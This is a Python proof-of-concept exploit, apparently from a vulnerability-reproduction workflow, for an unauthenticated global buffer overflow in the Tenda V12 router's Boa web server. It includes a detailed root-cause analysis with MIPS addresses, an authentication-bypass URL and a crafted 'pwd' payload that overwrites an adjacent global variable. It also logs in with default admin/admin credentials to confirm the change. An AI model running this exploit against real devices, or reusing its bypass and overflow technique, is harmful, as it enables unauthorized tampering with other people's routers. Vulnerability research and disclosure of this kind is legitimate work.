#!/usr/bin/env python3
"""VULN-v12-sweep2-formrconfig-pwd -- Tenda V12 V56.1.1.11 /boaform/formRconfig
"pwd" parameter global buffer overflow (g_rUserPass -> g_login_username).

Component: vendor /bin/boa (Boa/0.93.15, unmodified MIPS32 big-endian), handler
formRconfig @ 0x49d988 (registered via boaFormDefine as /boaform/formRconfig).

Root cause (static, from work/rootfs/bin/boa):
  0x49dbe0..0x49dc28  boaGetVar(req, "uid", "") / boaGetVar(req, "pwd", "")
  0x49dc44..0x49dc4c  uid[0] != 0 and pwd[0] != 0 required
  0x49dc74  jalr  boaAddUser(uid, pwd, "administrators", 0, 0)  -> returns 0
  0x49dc84  beqz  -> 0x49dcc0 (always taken, boaAddUser is a 0-return stub)
  0x49dcc0  lw  $a0, GOT->g_rUserName        ; 0x531034, 31-byte .bss global
  0x49dcd0  jalr strcpy(g_rUserName, uid)    ; unbounded
  0x49dcdc  lw  $a0, GOT->g_rUserPass        ; 0x530ff4, 31-byte .bss global
  0x49dcec  jalr strcpy(g_rUserPass, pwd)    ; unbounded

.bss adjacency (symbols from work/boa_syms.txt):
  0x530fe8 status            12
  0x530ff4 g_rUserPass       31   <- strcpy destination for "pwd"
  0x531013 (1 byte padding)
  0x531014 g_login_username  31   <- first adjacent global (login-user display)
  0x531034 g_rUserName       31   <- strcpy destination for "uid"
  0x531054 en_cipherstream 2049   <- adjacent to g_rUserName (rc4_encrypt)
  0x531858 tmpEntry         556
  0x531a84 _end

  pwd offset 32 lands on g_login_username[0] (0x530ff4 + 32 = 0x531014), so
  strcpy(g_rUserPass, pwd) with a 37-byte pwd ("A"*32 + "PWNED") rewrites the
  global g_login_username to "PWNED".

Reachability: formRconfig has no auth check of its own.  The ordinary path
/boaform/formRconfig is gated by Boa's "Auth /boaform/admin" rule
(unauthenticated POST -> 302 /admin/login.asp, handler never runs; control A).
The auth_authorize prefix-boundary flaw (REPORT-VULN-v12-misc-authbypass.md)
lets the handler run with no session through
/boaform/adminX/boaform/admin/formRconfig.

Observation: /admin/user-password.asp is an ASP page that renders
`getInfo("login-user")`, i.e. the global g_login_username
(getInfo @0x47be6c, 0x47bfc8 strcmp(arg,"login-user") -> 0x47bff8 boaWrite("%s",
g_login_username)).  The page is only served to an authenticated session, so
the PoC logs in with the lab's default admin/admin (source-IP session, no
cookie) purely to read the rendered value; the trigger request itself is the
unauthenticated bypass path.  The PoC shows the value "admin" before the
overflow and "PWNED" after.

Measured behaviour (this run): no crash at pwd length 31/64/128/256/1024/4096/
65536 or uid length up to 100000; the payload corrupts the adjacent global and
changes the rendered login-user value.  DoS/RCE is NOT claimed.

Flow of this PoC (every request carries the X-Repro-Nonce header):
  0. baseline: GET /admin/login.asp -> 200
  1. setup: GET /easySet.html -> 302 login (lab starts unauthenticated)
  2. control A: unauth POST /boaform/formRconfig (direct path) -> 302 login;
     GET /admin/user-password.asp -> 302 login (still unauthenticated)
  3. magic: POST /boaform/admin/formLogin (admin/admin) -> 301
     GET /admin/user-password.asp -> 200 and login-user value == "admin"
  4. control B (boundary): bypass formRconfig with pwd = "A"*31 (still inside
     g_rUserPass, NUL in the padding byte) -> 301; page still shows "admin"
  5. trigger: bypass formRconfig with pwd = "A"*32 + "PWNED" (pwd offset 32 lands
     on g_login_username[0]) -> 301; GET /admin/user-password.asp -> 200 and
     login-user value == "PWNED" (adjacent-global state change), Boa alive

Note: the overflowed global persists in the process; restart the lab container
between runs (docker restart <container>) and re-query the -P host port.

Usage:
    python3 poc/vuln-v12-sweep2-formrconfig-pwd.py --target http://127.0.0.1:57033
    python3 poc/vuln-v12-sweep2-formrconfig-pwd.py --target 127.0.0.1 --port 57033
"""
import argparse
import json
import os
import re
import socket
import sys
import traceback
import urllib.parse

DIRECT_PATH = "/boaform/formRconfig"
BYPASS_PATH = "/boaform/adminX/boaform/admin/formRconfig"
LOGIN_PATH = "/boaform/admin/formLogin"
SHOW_PATH = "/admin/user-password.asp"
LOGIN_USER_OFF = 32          # g_login_username - g_rUserPass = 0x531014-0x530ff4
SAFE_LEN = 31                # boundary: inside g_rUserPass, does not touch g_login_username
MARK = "PWNED"
TRIGGER_PWD = "A" * LOGIN_USER_OFF + MARK


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=8):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def get(host, port, path, timeout=4):
    return http_raw(host, port, "GET", path, timeout=timeout)


def is_alive(host, port, timeout=1.5):
    r, _ = get(host, port, "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


def login_user(r):
    """Extract the rendered getInfo('login-user') value from the ASP page."""
    if r is None or r.status != 200:
        return None
    body = r.body.decode("latin1", "replace")
    m = re.search(r"Login User:.*?<font size=2>([^<]*)<", body, re.S)
    return m.group(1) if m else None


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d path=%s" % (host, port, DIRECT_PATH))

    checks = Checks()

    # 0. baseline: Boa must be up (fresh container / lab restarted after a run)
    if not checks.add("baseline: GET /admin/login.asp -> 200 (Boa alive)",
                      is_alive(host, port, timeout=4)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # 1. lab starts unauthenticated
    r, err = get(host, port, "/easySet.html")
    checks.add("setup: lab starts unauthenticated (GET /easySet.html -> 302 login)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status if r else None,
                                          r.location if r else err))

    # 2. control A: direct path is gated, handler does not run; page gated too
    trig_fields = {"yes": "1", "writable": "0", "portFlag": "0",
                   "uid": "u", "pwd": TRIGGER_PWD}
    r, err = post_form(host, port, DIRECT_PATH, trig_fields)
    rpage, _ = get(host, port, SHOW_PATH)
    checks.add("control A: unauth direct /boaform/formRconfig -> 302 login, "
               "/admin/user-password.asp -> 302 login (handler not reached)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location
               and rpage is not None and rpage.status == 302,
               "status=%s location=%s page=%s" % (r.status if r else None,
                                                  r.location if r else "",
                                                  rpage.status if rpage else None))

    # 3. log in with the lab's default admin/admin (source-IP session) to read the page
    r, err = post_form(host, port, LOGIN_PATH,
                       {"save": "Login", "username": "admin", "password": "admin"})
    ok_login = r is not None and r.status == 301
    rpage, _ = get(host, port, SHOW_PATH)
    v0 = login_user(rpage)
    checks.add("login admin/admin; /admin/user-password.asp -> 200 login-user == 'admin'",
               ok_login and v0 == "admin",
               "login=%s page=%s value=%r" % (r.status if r else None,
                                              rpage.status if rpage else None, v0))

    # 4. control B (boundary): pwd 31 bytes stays inside g_rUserPass, page unchanged
    f_safe = dict(trig_fields, pwd="A" * SAFE_LEN)
    r, err = post_form(host, port, BYPASS_PATH, f_safe)
    rpage, _ = get(host, port, SHOW_PATH)
    v1 = login_user(rpage)
    checks.add("control B: bypass path + pwd=31B (inside g_rUserPass) -> 301, "
               "login-user still 'admin'",
               r is not None and r.status == 301 and v1 == "admin" and is_alive(host, port),
               "status=%s value=%r" % (r.status if r else None, v1))

    # 5. trigger: pwd offset 32 lands on g_login_username[0] -> adjacent global rewritten
    r, err = post_form(host, port, BYPASS_PATH, trig_fields)
    rpage, _ = get(host, port, SHOW_PATH)
    v2 = login_user(rpage)
    checks.add("trigger: bypass path + pwd='A'*32+'PWNED' (offset 32 -> g_login_username[0]) "
               "-> 301, login-user == 'PWNED', Boa alive",
               r is not None and r.status == 301 and v2 == MARK and is_alive(host, port),
               "status=%s value=%r alive=%s" % (r.status if r else None, v2,
                                                is_alive(host, port)))

    if args.json:
        print(json.dumps({"checks": checks.items, "trigger_pwd_len": len(TRIGGER_PWD),
                          "safe_len": SAFE_LEN}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formRconfig boaGetVar('pwd') -> strcpy@0x49dcec(dst=g_rUserPass 0x530ff4, 31B) no length "
        "check after boaAddUser returns 0; pwd offset 32 = g_login_username@0x531014; controlA "
        "unauth direct path 302 / page 302; login admin admin; controlB pwd=31B -> login-user "
        "still admin; trigger via /boaform/adminX/boaform/admin/formRconfig pwd=32xA+'PWNED' -> "
        "login-user == 'PWNED' (state change) while Boa remains alive"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formRconfig overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
